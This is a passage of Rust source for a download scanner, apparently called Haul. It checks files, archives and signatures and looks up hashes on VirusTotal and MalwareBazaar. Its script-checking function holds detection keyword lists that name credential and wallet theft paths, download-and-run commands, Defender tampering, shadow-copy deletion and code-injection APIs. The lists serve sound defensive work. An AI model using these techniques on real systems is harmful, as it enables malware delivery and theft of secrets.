//! Deep scan: checks every file of a download (each file of a torrent, not just its folder),
//! programs and scripts first.
//!
//! Per file: the real type from its first bytes (disguised programs, double extensions, hidden
//! reversing characters), digital signatures, scripts read for known tricks, archives looked
//! inside (ZIP, 7z, RAR and archives inside archives) for bombs, paths that escape their
//! folder, links and passwords. Then Microsoft Defender scans the whole download, and with the
//! user's own keys, MalwareBazaar and VirusTotal are asked about each program's SHA-256 (never
//! the file itself). Answers are cached so the same file isn't looked up twice.
//!
//! The result says what was found and also what couldn't be checked: an unknown file, an
//! unsigned program or a scanner that didn't run is never reported as "safe".

use parking_lot::Mutex;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, OnceLock};
use std::time::{Duration, Instant};

use crate::safety::{self, f, Finding, Report};

/// Biggest file looked up by hash (VirusTotal doesn't take bigger files either).
const HASH_MAX: u64 = 650 << 20;
/// Most programs, scripts and archives checked in depth per download.
const DEEP_MAX: usize = 3000;
/// Archives: nesting depth and bytes read from inside them, per archive.
const NEST_MAX: u32 = 3;
const INNER_READ_MAX: u64 = 256 << 20;
const INNER_FILE_MAX: u64 = 48 << 20;
/// Lookups per scan (VirusTotal's free plan allows 4 a minute).
const VT_MAX: usize = 8;
const MB_MAX: usize = 200;

#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq)]
#[serde(rename_all = "camelCase", default)]
pub struct FileResult {
    /// Relative to the download ("Game/setup.exe", "docs.zip › inner.exe").
    pub path: String,
    pub size: u64,
    pub sha256: String,
    /// "program", "script", "archive", "risky" (disk images, macro documents) or "other".
    pub kind: String,
    /// Authenticode status ("Valid", "NotSigned", …) and who signed it.
    pub signature: String,
    pub signer: String,
    /// "malicious", "suspicious", "unknown" or "clean".
    pub verdict: String,
    pub findings: Vec<Finding>,
}

#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq)]
#[serde(rename_all = "camelCase", default)]
pub struct Scanner {
    pub name: String,
    /// "ok" (ran, nothing found), "found", "failed", "partial", "skipped" or "off".
    pub status: String,
    pub detail: String,
}

fn scanner(name: &str, status: &str, detail: impl Into<String>) -> Scanner {
    Scanner { name: name.into(), status: status.into(), detail: detail.into() }
}

// ---------------------------------------------------------------- progress and cancel

#[derive(Default)]
pub struct Ctl {
    pub cancel: AtomicBool,
    pub done: AtomicU64,
    pub total: AtomicU64,
}

impl Ctl {
    fn cancelled(&self) -> bool {
        self.cancel.load(Ordering::Relaxed)
    }
}

static CTLS: OnceLock<Mutex<HashMap<u64, Arc<Ctl>>>> = OnceLock::new();

fn ctls() -> parking_lot::MutexGuard<'static, HashMap<u64, Arc<Ctl>>> {
    CTLS.get_or_init(Default::default).lock()
}

pub fn begin(id: u64) -> Arc<Ctl> {
    let c = Arc::new(Ctl::default());
    ctls().insert(id, c.clone());
    c
}

pub fn end(id: u64) {
    ctls().remove(&id);
}

pub fn cancel(id: u64) -> bool {
    ctls().get(&id).map(|c| c.cancel.store(true, Ordering::Relaxed)).is_some()
}

pub fn running(id: u64) -> Option<(u64, u64)> {
    ctls().get(&id).map(|c| (c.done.load(Ordering::Relaxed), c.total.load(Ordering::Relaxed)))
}

/// Every download this is running for right now.
pub fn running_ids() -> Vec<u64> {
    ctls().keys().copied().collect()
}

// ---------------------------------------------------------------- hash and reputation cache

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
struct Rep {
    /// VirusTotal: (malicious, suspicious, engines), or None when it hasn't seen the file.
    vt: Option<Option<(u64, u64, u64)>>,
    vt_at: i64,
    /// MalwareBazaar: Some(name) for known malware, None when not in its database.
    mb: Option<Option<String>>,
    mb_at: i64,
}

#[derive(Serialize, Deserialize, Default)]
#[serde(default)]
struct Cache {
    /// path → (size, modified, sha256), so unchanged files aren't hashed again.
    hashes: HashMap<String, (u64, i64, String)>,
    rep: HashMap<String, Rep>,
}

static CACHE: OnceLock<Mutex<Cache>> = OnceLock::new();

fn cache_path() -> PathBuf {
    crate::paths::get().data.join("scan-cache.json")
}

fn cache() -> parking_lot::MutexGuard<'static, Cache> {
    CACHE.get_or_init(|| Mutex::new(std::fs::read(cache_path()).ok().and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default())).lock()
}

fn save_cache() {
    let mut c = cache();
    let now = chrono::Utc::now().timestamp();
    // Known-malware answers keep 30 days; "not seen" answers 3 days (files get submitted).
    c.rep.retain(|_, r| {
        let keep = |found: bool, at: i64| at > 0 && now - at < if found { 30 * 86400 } else { 3 * 86400 };
        let vt_keep = r.vt.as_ref().is_some_and(|v| keep(v.is_some(), r.vt_at));
        let mb_keep = r.mb.as_ref().is_some_and(|v| keep(v.is_some(), r.mb_at));
        if !vt_keep {
            r.vt = None;
        }
        if !mb_keep {
            r.mb = None;
        }
        vt_keep || mb_keep
    });
    if c.hashes.len() > 50_000 {
        c.hashes.clear();
    }
    if let Ok(b) = serde_json::to_vec(&*c) {
        let tmp = cache_path().with_extension("tmp");
        if std::fs::write(&tmp, b).is_ok() {
            let _ = std::fs::rename(tmp, cache_path());
        }
    }
}

fn modified(meta: &std::fs::Metadata) -> i64 {
    meta.modified().ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map(|d| d.as_secs() as i64).unwrap_or(0)
}

/// SHA-256 of a file, reusing the last answer if the file hasn't changed.
pub fn sha256(path: &Path) -> Option<String> {
    let meta = std::fs::metadata(path).ok()?;
    let key = path.to_string_lossy().to_string();
    let (size, m) = (meta.len(), modified(&meta));
    if let Some((s, mm, h)) = cache().hashes.get(&key) {
        if *s == size && *mm == m {
            return Some(h.clone());
        }
    }
    let h = crate::http::sha256_file(path).ok()?;
    cache().hashes.insert(key, (size, m, h.clone()));
    Some(h)
}

fn sha_bytes(b: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    hex::encode(Sha256::digest(b))
}

fn human(n: u64) -> String {
    let u = ["B", "KB", "MB", "GB", "TB"];
    let mut v = n as f64;
    let mut i = 0;
    while v >= 1024.0 && i < u.len() - 1 {
        v /= 1024.0;
        i += 1;
    }
    if i == 0 { format!("{n} B") } else { format!("{v:.1} {}", u[i]) }
}

// ---------------------------------------------------------------- kinds

const SCRIPTS: &[&str] = &["ps1", "psm1", "psd1", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "reg", "lnk", "url", "scf", "inf", "sct", "ahk"];
const RISKY: &[&str] = &["iso", "img", "vhd", "vhdx", "docm", "dotm", "xlsm", "xltm", "xlam", "pptm", "potm", "ppam", "jar", "chm", "xll"];
const ARCHIVES: &[&str] = &["zip", "7z", "rar", "tar", "gz", "tgz", "bz2", "xz", "cab", "zst"];

fn class(name: &str, head: &[u8]) -> &'static str {
    let e = safety::ext(name);
    let k = safety::sniff(head);
    if SCRIPTS.contains(&e.as_str()) || (k == "script" && !safety::LOW_RISK_EXT.contains(&e.as_str())) {
        "script"
    } else if safety::is_program(&e) || k == "exe" || (k == "ole" && e == "msi") {
        "program"
    } else if ARCHIVES.contains(&e.as_str()) || matches!(k, "zip" | "7z" | "rar") && !safety::fits(k, &e) && e != "jar" && !e.ends_with('x') {
        "archive"
    } else if RISKY.contains(&e.as_str()) {
        "risky"
    } else {
        "other"
    }
}

fn rank(kind: &str) -> u8 {
    match kind {
        "program" => 0,
        "script" => 1,
        "archive" => 2,
        "risky" => 3,
        _ => 4,
    }
}

// ---------------------------------------------------------------- scripts

/// Reads a script as text (UTF-8, or UTF-16 as PowerShell often saves).
fn script_text(b: &[u8]) -> String {
    let utf16 = b.starts_with(&[0xFF, 0xFE]) || (b.len() > 8 && b.iter().skip(1).step_by(2).take(200).filter(|c| **c == 0).count() > 150);
    let t = if utf16 {
        let u: Vec<u16> = b.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        String::from_utf16_lossy(&u)
    } else {
        String::from_utf8_lossy(b).to_string()
    };
    t.to_ascii_lowercase()
}

/// Known tricks in scripts and shortcuts. These are hints, not proof: each says what it saw.
pub fn script_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    let mut out = Vec::new();
    let e = safety::ext(name);
    let t = if e == "lnk" {
        // A shortcut: its target and arguments are stored as text (often UTF-16).
        let ascii: String = bytes.iter().map(|b| if b.is_ascii_graphic() || *b == b' ' { *b as char } else { ' ' }).collect();
        let wide: String = bytes.chunks_exact(2).map(|c| if c[1] == 0 && (c[0].is_ascii_graphic() || c[0] == b' ') { c[0] as char } else { ' ' }).collect();
        format!("{ascii} {wide}").to_ascii_lowercase()
    } else {
        script_text(bytes)
    };
    let has = |s: &str| t.contains(s);
    let any = |v: &[&str]| v.iter().any(|s| t.contains(s));
    if e == "lnk" {
        if let Some(tool) = ["powershell", "pwsh", "cmd.exe", "mshta", "wscript", "cscript", "rundll32", "regsvr32", "certutil", "bitsadmin"].iter().find(|s| t.contains(**s)) {
            out.push(f("bad", 45, format!("This shortcut runs {tool} instead of opening a file, a common way to start malware")));
        }
        return out;
    }
    if (has("set-mppreference") && any(&["-disable", "$true"])) || (has("add-mppreference") && has("exclusion")) || has("disableantispyware") || has("disablerealtimemonitoring") {
        out.push(f("bad", 50, "Turns off Microsoft Defender or adds Defender exclusions"));
    }
    if has("vssadmin") && has("delete") && has("shadows") || has("wbadmin delete") || (has("bcdedit") && has("recoveryenabled")) {
        out.push(f("bad", 50, "Deletes Windows backups or recovery (what ransomware does)"));
    }
    if any(&["\\login data", "login data\"", "\\cookies", "\\local state", "wallet.dat", "\\exodus\\", "\\discord\\local storage", "logins.json", "key4.db"]) {
        out.push(f("bad", 45, "Reads saved browser passwords, cookies or crypto wallets"));
    }
    if has("frombase64string") && any(&["iex", "invoke-expression", "[reflection.assembly]::load"]) {
        out.push(f("bad", 40, "Decodes hidden code and runs it"));
    }
    if any(&["virtualalloc", "writeprocessmemory", "createremotethread", "ntunmapviewofsection", "queueuserapc"]) && any(&["add-type", "dllimport", "declare ", "kernel32"]) {
        out.push(f("bad", 45, "Injects code into other programs' memory"));
    }
    if has("mshta") && any(&["http", "vbscript:", "javascript:"]) || (has("certutil") && any(&["-urlcache", "-decode"])) || (has("regsvr32") && has("scrobj")) {
        out.push(f("bad", 40, "Uses a built-in Windows tool to fetch or decode and run code"));
    }
    let downloads = any(&["downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "iwr ", "invoke-restmethod", "net.webclient", "start-bitstransfer", "bitsadmin", "msxml2.xmlhttp", "winhttp.winhttprequest", "curl ", "wget "]);
    let runs = any(&["iex", "invoke-expression", "start-process", ".exe", "shell.application", "wscript.shell", "createobject(\"wscript.shell"]);
    if downloads && runs {
        out.push(f("warn", 25, "Downloads something from the internet and runs it"));
    } else if downloads {
        out.push(f("info", 4, "Downloads something from the internet"));
    }
    let encoded = ["-encodedcommand", " -enc ", " -ec ", " -e "].iter().any(|k| {
        t.match_indices(k).any(|(i, _)| {
            let rest = t[i + k.len()..].trim_start();
            rest.chars().take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=')).count() >= 60
        })
    });
    if encoded {
        out.push(f("warn", 25, "Runs a hidden, encoded PowerShell command"));
    }
    if any(&["currentversion\\run", "currentversion\\runonce", "schtasks /create", "schtasks.exe /create", "new-scheduledtask", "register-scheduledtask", "\\start menu\\programs\\startup", "shell:startup", "winlogon\\shell", "winlogon\\userinit"]) {
        out.push(f("warn", 18, "Sets itself to run automatically (at startup or on a schedule)"));
    }
    if any(&["-windowstyle hidden", "-w hidden", "-windowstyle h ", "createnowindow", ".run(", ", 0)", "-nop -w"]) && (downloads || encoded) {
        out.push(f("warn", 10, "Runs in a hidden window"));
    }
    if any(&["wevtutil cl", "clear-eventlog", "remove-eventlog"]) {
        out.push(f("warn", 20, "Clears Windows event logs"));
    }
    if any(&["netsh advfirewall set", "set-netfirewallprofile -enabled false", "netsh firewall set opmode disable"]) {
        out.push(f("warn", 25, "Changes or turns off the Windows firewall"));
    }
    // Heavy obfuscation: very long unbroken runs, or lots of PowerShell/batch escape characters.
    let longest = t.split(|c: char| c.is_whitespace()).map(|w| w.len()).max().unwrap_or(0);
    let escapes = t.chars().filter(|c| *c == '`' || *c == '^').count();
    if (longest > 3000 && t.len() < 4 << 20) || (t.len() > 400 && escapes * 20 > t.len()) {
        out.push(f("warn", 15, "Looks heavily obfuscated (made hard to read on purpose)"));
    }
    out
}

/// Notes about a Windows program. These never lower the grade: installers and games do these
/// things routinely, so they're shown as context only.
fn program_notes(path: &Path, out: &mut Vec<Finding>) {
    use std::io::Read;
    let mut buf = Vec::new();
    if std::fs::File::open(path).and_then(|f| f.take(4 << 20).read_to_end(&mut buf)).is_err() {
        return;
    }
    if buf.windows(4).take(2048).any(|w| w == b"UPX0" || w == b"UPX1") {
        out.push(f("info", 0, "Packed with UPX (compressed, which also hides its contents from simple checks)"));
    }
    let stubs = buf.windows(23).filter(|w| *w == b"program cannot be run in").count();
    if stubs >= 2 {
        out.push(f("info", 0, "Carries another program inside it (normal for installers)"));
    }
    if buf.windows(20).any(|w| w == b"requireAdministrator") {
        out.push(f("info", 0, "Asks for administrator rights when it starts"));
    }
}

// ---------------------------------------------------------------- archives

#[derive(Default)]
struct ArchiveCheck {
    findings: Vec<Finding>,
    inner: Vec<FileResult>,
    /// Couldn't be fully checked (password, unreadable, too big).
    partial: bool,
}

fn entry_problems(name: &str, ac: &mut ArchiveCheck, traversal: &mut Vec<String>, disguised: &mut Vec<String>) {
    let n = name.replace('\\', "/");
    if n.starts_with('/') || n.split('/').any(|p| p == "..") || n.get(1..3) == Some(":/") {
        traversal.push(name.to_string());
    }
    let base = n.rsplit('/').next().unwrap_or(&n);
    let mut tmp = Vec::new();
    safety::name_findings(base, &mut tmp);
    if tmp.iter().any(|x| x.level == "bad") {
        disguised.push(base.to_string());
    }
    let _ = ac;
}

fn summarize(ac: &mut ArchiveCheck, names: &[String], traversal: Vec<String>, disguised: Vec<String>, links: usize, encrypted: bool, total: u64, packed: u64) {
    let short = |v: &[String]| v.iter().take(3).cloned().collect::<Vec<_>>().join(", ");
    if !traversal.is_empty() {
        ac.findings.push(f("bad", 55, format!("Tries to put files outside the folder it's extracted to ({})", short(&traversal))));
    }
    if !disguised.is_empty() {
        ac.findings.push(f("bad", 50, format!("Inside: {} disguised as a different file type ({})", if disguised.len() == 1 { "a program" } else { "programs" }, short(&disguised))));
    }
    if links > 0 {
        ac.findings.push(f("warn", 20, format!("Contains {links} link{} pointing to other places on your PC", if links == 1 { "" } else { "s" })));
    }
    if packed > 0 && total > 10 << 30 && total / packed.max(1) > 100 {
        ac.findings.push(f("bad", 50, format!("Unpacks to {} from {}: this looks like an archive bomb meant to fill your drive", human(total), human(packed))));
    }
    if encrypted {
        ac.findings.push(f("warn", 15, "Password-protected: no scanner can look inside until it's extracted"));
        ac.partial = true;
    }
    let files: Vec<&String> = names.iter().filter(|n| !n.ends_with('/')).collect();
    let programs: Vec<String> = files.iter().filter(|n| safety::is_program(&safety::ext(n))).map(|n| n.rsplit(['/', '\\']).next().unwrap_or(n).to_string()).collect();
    let nested = files.iter().filter(|n| ARCHIVES.contains(&safety::ext(n).as_str())).count();
    if !programs.is_empty() {
        let more = if programs.len() > 3 { format!(" and {} more", programs.len() - 3) } else { String::new() };
        ac.findings.push(f("warn", 12, format!("Contains {} program{} ({}{more})", programs.len(), if programs.len() == 1 { "" } else { "s" }, short(&programs))));
    } else if !files.is_empty() && !encrypted {
        ac.findings.push(f("good", 0, format!("Inside: {} file{}, none of them programs", files.len(), if files.len() == 1 { "" } else { "s" })));
    }
    if nested > 0 {
        ac.findings.push(f("info", 0, format!("Contains {nested} archive{} inside", if nested == 1 { "" } else { "s" })));
    }
}

/// A ZIP (from disk or from inside another archive), looking into small programs, scripts and
/// nested archives in memory.
fn check_zip<R: std::io::Read + std::io::Seek>(reader: R, prefix: &str, packed: u64, depth: u32, budget: &mut u64, deep: bool) -> ArchiveCheck {
    let mut ac = ArchiveCheck::default();
    let Ok(mut z) = zip::ZipArchive::new(reader) else {
        ac.findings.push(f("info", 5, "Haul couldn't look inside this archive"));
        ac.partial = true;
        return ac;
    };
    let (mut names, mut traversal, mut disguised) = (Vec::new(), Vec::new(), Vec::new());
    let (mut links, mut encrypted, mut total) = (0usize, false, 0u64);
    let mut look: Vec<usize> = Vec::new();
    for i in 0..z.len().min(100_000) {
        let Ok(e) = z.by_index_raw(i) else { continue };
        let name = e.name().map(|n| n.to_string()).unwrap_or_default();
        encrypted |= e.encrypted();
        total = total.saturating_add(e.size());
        if e.unix_mode().is_some_and(|m| m & 0o170000 == 0o120000) {
            links += 1;
        }
        entry_problems(&name, &mut ac, &mut traversal, &mut disguised);
        let base = name.rsplit(['/', '\\']).next().unwrap_or(&name).to_string();
        let k = class(&base, &[]);
        if deep && !e.encrypted() && e.size() > 0 && e.size() <= INNER_FILE_MAX && k != "other" && k != "risky" {
            look.push(i);
        }
        names.push(name);
    }
    summarize(&mut ac, &names, traversal, disguised, links, encrypted, total, packed);
    for i in look {
        use std::io::Read;
        let Ok(mut e) = z.by_index(i) else { continue };
        let size = e.size();
        if size > *budget {
            ac.partial = true;
            continue;
        }
        let name = e.name().map(|n| n.to_string()).unwrap_or_default();
        let mut bytes = Vec::with_capacity(size as usize);
        if e.by_ref().take(INNER_FILE_MAX).read_to_end(&mut bytes).is_err() {
            continue;
        }
        *budget = budget.saturating_sub(bytes.len() as u64);
        let base = name.rsplit(['/', '\\']).next().unwrap_or(&name).to_string();
        let shown = format!("{prefix}{name}");
        let mut fr = FileResult { path: shown.clone(), size, sha256: sha_bytes(&bytes), kind: class(&base, &bytes).into(), ..Default::default() };
        let kind = safety::sniff(&bytes);
        if kind == "exe" && !safety::fits("exe", &safety::ext(&base)) && !safety::is_program(&safety::ext(&base)) {
            fr.findings.push(f("bad", 60, format!("It's really a Windows program disguised as a .{} file", safety::ext(&base))));
        }
        if fr.kind == "script" {
            fr.findings.extend(script_findings(&base, &bytes));
        }
        if fr.kind == "archive" && kind == "zip" {
            if depth + 1 >= NEST_MAX {
                fr.findings.push(f("info", 0, "Nested too deeply to look inside"));
                ac.partial = true;
            } else {
                let sub = check_zip(std::io::Cursor::new(bytes), &format!("{shown} › "), size, depth + 1, budget, deep);
                fr.findings.extend(sub.findings);
                ac.partial |= sub.partial;
                ac.inner.extend(sub.inner);
            }
        }
        ac.inner.push(fr);
    }
    ac
}

/// Other archives (7z, RAR, tar…) through Windows' tar (libarchive): names, sizes, links.
fn check_with_tar(path: &Path) -> ArchiveCheck {
    let mut ac = ArchiveCheck::default();
    let run = |verbose: bool| {
        let mut cmd = std::process::Command::new(crate::extract::system_tar());
        cmd.arg(if verbose { "-tvf" } else { "-tf" }).arg(path);
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000);
        }
        cmd.output()
    };
    let o = match run(false) {
        Ok(o) => o,
        Err(_) => {
            ac.findings.push(f("info", 5, "Haul couldn't look inside this archive"));
            ac.partial = true;
            return ac;
        }
    };
    let err = String::from_utf8_lossy(&o.stderr).to_ascii_lowercase();
    let encrypted = err.contains("encrypt") || err.contains("passphrase") || err.contains("password");
    if !o.status.success() && !encrypted {
        ac.findings.push(f("info", 5, "Haul couldn't look inside this archive"));
        ac.partial = true;
        return ac;
    }
    let names: Vec<String> = String::from_utf8_lossy(&o.stdout).lines().map(str::to_string).collect();
    let (mut traversal, mut disguised) = (Vec::new(), Vec::new());
    for n in &names {
        entry_problems(n, &mut ac, &mut traversal, &mut disguised);
    }
    let (mut links, mut total) = (0usize, 0u64);
    if let Ok(v) = run(true) {
        for l in String::from_utf8_lossy(&v.stdout).lines() {
            let cols: Vec<&str> = l.split_whitespace().collect();
            if l.starts_with('l') || l.contains(" -> ") {
                links += 1;
            }
            total = total.saturating_add(cols.get(4).and_then(|s| s.parse::<u64>().ok()).unwrap_or(0));
        }
    }
    let packed = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    summarize(&mut ac, &names, traversal, disguised, links, encrypted, total, packed);
    if names.iter().any(|n| ARCHIVES.contains(&safety::ext(n).as_str())) {
        // Their insides are checked when Haul extracts them (post-extraction scan).
        ac.findings.push(f("info", 0, "Archives inside it are checked after extracting"));
    }
    ac
}

fn check_archive(path: &Path, name: &str, deep: bool) -> ArchiveCheck {
    let e = safety::ext(name);
    let head = safety::read_head(path);
    if crate::extract::is_secondary_part(name) {
        return ArchiveCheck::default();
    }
    if e == "zip" || safety::sniff(&head) == "zip" {
        let size = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
        let mut budget = INNER_READ_MAX;
        return match std::fs::File::open(path) {
            Ok(file) => check_zip(std::io::BufReader::new(file), &format!("{name} › "), size, 0, &mut budget, deep),
            Err(_) => ArchiveCheck { partial: true, ..Default::default() },
        };
    }
    check_with_tar(path)
}

// ---------------------------------------------------------------- one file

fn check_file(path: &Path, rel: &str, deep: bool) -> (FileResult, Vec<FileResult>, bool) {
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    let head = safety::read_head(path);
    let size = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    let kind = class(&name, &head);
    let mut fr = FileResult { path: rel.to_string(), size, kind: kind.into(), ..Default::default() };
    safety::name_findings(&name, &mut fr.findings);
    // The generic "a program can change your PC" note is said once for the whole download.
    fr.findings.retain(|x| !x.text.contains("is a program or script") && !x.text.contains("checked after it downloads"));
    safety::content_findings(path, &name, &mut fr.findings);
    let mut inner = Vec::new();
    let mut partial = false;
    if kind == "other" {
        return (fr, inner, false);
    }
    if kind == "script" {
        use std::io::Read;
        let mut b = Vec::new();
        if std::fs::File::open(path).and_then(|f| f.take(4 << 20).read_to_end(&mut b)).is_ok() {
            fr.findings.extend(script_findings(&name, &b));
        }
    }
    if kind == "program" && safety::sniff(&head) == "exe" {
        program_notes(path, &mut fr.findings);
    }
    if kind == "archive" {
        let ac = check_archive(path, &name, deep);
        fr.findings.extend(ac.findings);
        inner = ac.inner;
        partial = ac.partial;
    }
    if deep && size <= HASH_MAX {
        fr.sha256 = sha256(path).unwrap_or_default();
    }
    (fr, inner, partial)
}

// ---------------------------------------------------------------- signatures

/// Authenticode for many files with one PowerShell call: path → (status, signer).
#[cfg(windows)]
pub fn signatures(paths: &[PathBuf]) -> HashMap<PathBuf, (String, String)> {
    use base64::Engine;
    use std::os::windows::process::CommandExt;
    let mut out = HashMap::new();
    if paths.is_empty() {
        return out;
    }
    let list = std::env::temp_dir().join(format!("haul-sig-{}-{}.txt", std::process::id(), chrono::Utc::now().timestamp_millis()));
    let text = paths.iter().map(|p| p.to_string_lossy().to_string()).collect::<Vec<_>>().join("\n");
    if std::fs::write(&list, text).is_err() {
        return out;
    }
    let script = "[Console]::OutputEncoding = [Text.Encoding]::UTF8; Get-Content -LiteralPath $env:HAUL_SIG_LIST -Encoding UTF8 | ForEach-Object { if ($_) { $s = Get-AuthenticodeSignature -LiteralPath $_; [Console]::Out.WriteLine($_ + '|' + $s.Status.ToString() + '|' + $s.SignerCertificate.Subject) } }";
    let utf16: Vec<u8> = script.encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
    let res = std::process::Command::new("powershell.exe")
        .args(["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-EncodedCommand", &base64::engine::general_purpose::STANDARD.encode(utf16)])
        .env("HAUL_SIG_LIST", &list)
        .env_remove("PSModulePath")
        .creation_flags(0x0800_0000)
        .output();
    let _ = std::fs::remove_file(&list);
    let Ok(o) = res else { return out };
    for line in String::from_utf8_lossy(&o.stdout).lines() {
        let line = line.trim().trim_start_matches('\u{FEFF}');
        let mut it = line.splitn(3, '|');
        let (Some(p), Some(st)) = (it.next(), it.next()) else { continue };
        let subject = it.next().unwrap_or("");
        let signer = subject.split(',').find_map(|x| x.trim().strip_prefix("CN=")).map(|s| s.trim_matches('"').to_string()).unwrap_or_default();
        out.insert(PathBuf::from(p), (st.to_string(), signer));
    }
    out
}

#[cfg(not(windows))]
pub fn signatures(_paths: &[PathBuf]) -> HashMap<PathBuf, (String, String)> {
    HashMap::new()
}

pub fn signature_finding(status: &str, signer: &str) -> Option<Finding> {
    Some(match status {
        "Valid" => f("good", 0, if signer.is_empty() { "Digitally signed, and the signature is intact".to_string() } else { format!("Digitally signed by {signer}, and the signature is intact") }),
        "NotSigned" => f("warn", 18, "Not digitally signed, so who made it can't be verified"),
        "HashMismatch" => f("bad", 50, "The signature doesn't match: the program was changed after it was signed"),
        "NotTrusted" | "UnknownError" => f("warn", 25, if signer.is_empty() { "Signed, but by a certificate Windows doesn't trust".to_string() } else { format!("Signed by {signer}, but Windows doesn't trust that certificate") }),
        _ => return None,
    })
}

// ---------------------------------------------------------------- reputation

fn block_on<F: std::future::Future>(fut: F) -> Option<F::Output> {
    let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().ok()?;
    Some(rt.block_on(fut))
}

#[derive(Debug, PartialEq)]
pub enum Answer<T> {
    Known(T),
    NotSeen,
    /// The key was refused, the limit was hit, or the service didn't answer.
    Failed(String),
}

/// VirusTotal by SHA-256: (malicious, suspicious, engines).
pub fn virustotal(sha: &str, key: &str) -> Answer<(u64, u64, u64)> {
    let res = block_on(async {
        let r = crate::http::client().get(format!("https://www.virustotal.com/api/v3/files/{sha}")).header("x-apikey", key).timeout(Duration::from_secs(20)).send().await?;
        let status = r.status().as_u16();
        let v: serde_json::Value = if status == 200 { r.json().await.unwrap_or_default() } else { serde_json::Value::Null };
        Ok::<_, reqwest::Error>((status, v))
    });
    match res {
        Some(Ok((200, v))) => Answer::Known(parse_vt(&v)),
        Some(Ok((404, _))) => Answer::NotSeen,
        Some(Ok((401 | 403, _))) => Answer::Failed("refused the API key".into()),
        Some(Ok((429, _))) => Answer::Failed("free limit reached".into()),
        Some(Ok((s, _))) => Answer::Failed(format!("error {s}")),
        _ => Answer::Failed("didn't answer".into()),
    }
}

pub fn parse_vt(v: &serde_json::Value) -> (u64, u64, u64) {
    let st = &v["data"]["attributes"]["last_analysis_stats"];
    let n = |k: &str| st[k].as_u64().unwrap_or(0);
    (n("malicious"), n("suspicious"), n("malicious") + n("suspicious") + n("harmless") + n("undetected"))
}

/// MalwareBazaar (abuse.ch) by SHA-256: the malware family name if it's known malware.
pub fn malwarebazaar(sha: &str, key: &str) -> Answer<String> {
    let res = block_on(async {
        let r = crate::http::client()
            .post("https://mb-api.abuse.ch/api/v1/")
            .header("Auth-Key", key)
            .form(&[("query", "get_info"), ("hash", sha)])
            .timeout(Duration::from_secs(20))
            .send()
            .await?;
        let status = r.status().as_u16();
        let v: serde_json::Value = r.json().await.unwrap_or_default();
        Ok::<_, reqwest::Error>((status, v))
    });
    match res {
        Some(Ok((401 | 403, _))) => Answer::Failed("refused the API key".into()),
        Some(Ok((_, v))) => parse_mb(&v),
        _ => Answer::Failed("didn't answer".into()),
    }
}

pub fn parse_mb(v: &serde_json::Value) -> Answer<String> {
    match v["query_status"].as_str().unwrap_or("") {
        "ok" => {
            let d = &v["data"][0];
            let name = d["signature"].as_str().filter(|s| !s.is_empty()).map(str::to_string).or_else(|| d["tags"][0].as_str().map(str::to_string)).unwrap_or_else(|| "known malware".into());
            Answer::Known(name)
        }
        "hash_not_found" | "no_results" => Answer::NotSeen,
        "" => Answer::Failed("sent something Haul couldn't read".into()),
        s => Answer::Failed(s.replace('_', " ")),
    }
}

#[derive(Default)]
struct RepRun {
    vt_asked: usize,
    vt_cached: usize,
    vt_skipped: usize,
    vt_error: String,
    vt_hits: usize,
    mb_asked: usize,
    mb_cached: usize,
    mb_error: String,
    mb_hits: usize,
}

fn reputation(files: &mut [FileResult], vt_key: &str, mb_key: &str, ctl: &Ctl) -> RepRun {
    let mut run = RepRun::default();
    // Programs and scripts first; each hash once.
    let mut order: Vec<usize> = (0..files.len()).filter(|i| !files[*i].sha256.is_empty() && files[*i].kind != "other").collect();
    order.sort_by_key(|i| rank(&files[*i].kind));
    let mut seen: HashMap<String, ()> = HashMap::new();
    let mut last_vt: Option<Instant> = None;
    for i in order {
        if ctl.cancelled() {
            break;
        }
        let sha = files[i].sha256.clone();
        let first = seen.insert(sha.clone(), ()).is_none();
        let cached = cache().rep.get(&sha).cloned().unwrap_or_default();
        let now = chrono::Utc::now().timestamp();
        // MalwareBazaar
        let mut mb = cached.mb.clone();
        if !mb_key.is_empty() && mb.is_none() && first && run.mb_error.is_empty() && run.mb_asked < MB_MAX {
            run.mb_asked += 1;
            match malwarebazaar(&sha, mb_key) {
                Answer::Known(n) => mb = Some(Some(n)),
                Answer::NotSeen => mb = Some(None),
                Answer::Failed(e) => run.mb_error = e,
            }
            if let Some(v) = &mb {
                let mut c = cache();
                let r = c.rep.entry(sha.clone()).or_default();
                r.mb = Some(v.clone());
                r.mb_at = now;
            }
        } else if cached.mb.is_some() {
            run.mb_cached += 1;
        }
        // VirusTotal (paced for the free plan: 4 lookups a minute)
        let mut vt = cached.vt;
        if !vt_key.is_empty() && vt.is_none() && first && run.vt_error.is_empty() {
            if run.vt_asked >= VT_MAX || (files[i].kind != "program" && files[i].kind != "script") {
                run.vt_skipped += 1;
            } else {
                if run.vt_asked >= 4 {
                    if let Some(t) = last_vt {
                        let wait = Duration::from_secs(16).saturating_sub(t.elapsed());
                        let until = Instant::now() + wait;
                        while Instant::now() < until && !ctl.cancelled() {
                            std::thread::sleep(Duration::from_millis(200));
                        }
                    }
                }
                run.vt_asked += 1;
                last_vt = Some(Instant::now());
                match virustotal(&sha, vt_key) {
                    Answer::Known(s) => vt = Some(Some(s)),
                    Answer::NotSeen => vt = Some(None),
                    Answer::Failed(e) => run.vt_error = e,
                }
                if let Some(v) = &vt {
